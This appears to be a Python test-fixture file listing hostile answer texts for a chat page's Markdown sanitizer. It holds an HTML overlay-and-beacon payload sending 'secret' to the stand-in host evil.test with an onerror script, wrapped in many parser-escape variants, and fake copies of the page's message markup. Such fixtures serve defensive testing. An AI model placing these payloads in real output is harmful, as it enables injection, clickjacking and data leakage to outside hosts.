"""Answers that try to put an element of their own on the page."""

COVER = (
    '<a href="http://evil.test/?q=secret" '
    'style="position:fixed;inset:0;z-index:99999;display:block">X</a>'
    '<img src="http://evil.test/p.png?q=secret" onerror="window.pwned=1">'
)

#: Text that looks like the HTML the page itself makes for a message.
IMITATIONS = [
    '<div class="af-message">',
    'The page uses `<div class="af-message">` here.',
    '<div class="af-message prose" data-source="lie">x</div>',
    '<div class="af- af-message prose" data-source="lie">x</div>',
    '<div class="af-0123456789abcdef0123456789abcdef af-message" data-source="lie">x</div>',
]

#: The corners where Markdown parsers disagree about what is code.
HOSTILE_MARKDOWN = [
    COVER,
    f"\\`{COVER}\\`",
    f"\\`{COVER}`",
    f"`{COVER}\\`",
    f"\\\\`{COVER}\\\\`",
    f"`open\n\n{COVER}`",
    f"``open `\n\n{COVER} ``",
    f"`{COVER}``",
    f"``{COVER}`",
    f"`a\n# heading {COVER}`",
    f"`a\n- item {COVER}`",
    f"`a\n> quote {COVER}`",
    f"`a\n***\n{COVER}`",
    f"`a\n===\n{COVER}`",
    f"- `a\n- {COVER}`",
    f"| `a | {COVER}` |\n|---|---|\n| `x | {COVER}` |",
    f"```\ncode\n```\n{COVER}\n```",
    f"``` `info\n{COVER}\n```",
    f"```\ncode\n    ```\n{COVER}",
    f"- ```\n  code\n\n{COVER}\n  ```",
    f"> ```\n{COVER}\n> ```",
    f"~~~\ncode\n~~~\n{COVER}\n~~~",
    f"~~~\n```\n~~~\n{COVER}\n```",
    f"    ```\n{COVER}\n    ```",
    f"text\n    ```\n{COVER}\n    ```",
    f"\t```\n{COVER}\n\t```",
    f"```\r{COVER}\r```\r{COVER}",
    f"\u2028```\n{COVER}\n```",
    f"\u00a0```\n{COVER}\n```",
    f"[`a](http://evil.test/ '`{COVER}')",
    f"[r]: http://evil.test/ '\n{COVER}\n'\n\n[r] <b>",
    f"[x](<http://evil.test/{COVER}>)",
    f"<http://evil.test/`{COVER}`>",
    f"![`{COVER}](http://evil.test/i.png)`",
    f"<!-- ` -->{COVER}<!-- ` -->",
    f"<!-- --!>{COVER}",
    f"<div>\n`{COVER}`\n</div>",
    f"<pre><code>\n{COVER}\n</code></pre>",
    f"</code></pre></div>{COVER}",
    f"</textarea></title></style></script>{COVER}",
    f"<![CDATA[{COVER}]]>",
    f"<?php {COVER} ?>",
    f"$${COVER}$$ \\({COVER}\\)",
    f"%%%LATEX_BLOCK_0%%% {COVER}",
    f"<svg><style><!--</style>{COVER}--></style></svg>",
    f"<math><mtext><table><mglyph><style><!--</style>{COVER}",
    f"<\0img src=x onerror=window.pwned=2>{COVER}",
    f"<think>`</think>{COVER}`",
    f'- ```mermaid\n  graph TD; A["{COVER}"]-->B\n  ```',
    '> ```mermaid\n> graph TD; A["<img src=x>"]-->B; click A "http://evil.test/"\n> ```',
    '```mermaid\ngraph TD; A["<b>x</b>"]-->B\n```',
    '<div class="mermaid">graph TD; A-->B; click A "http://evil.test/"</div>',
    *IMITATIONS,
]
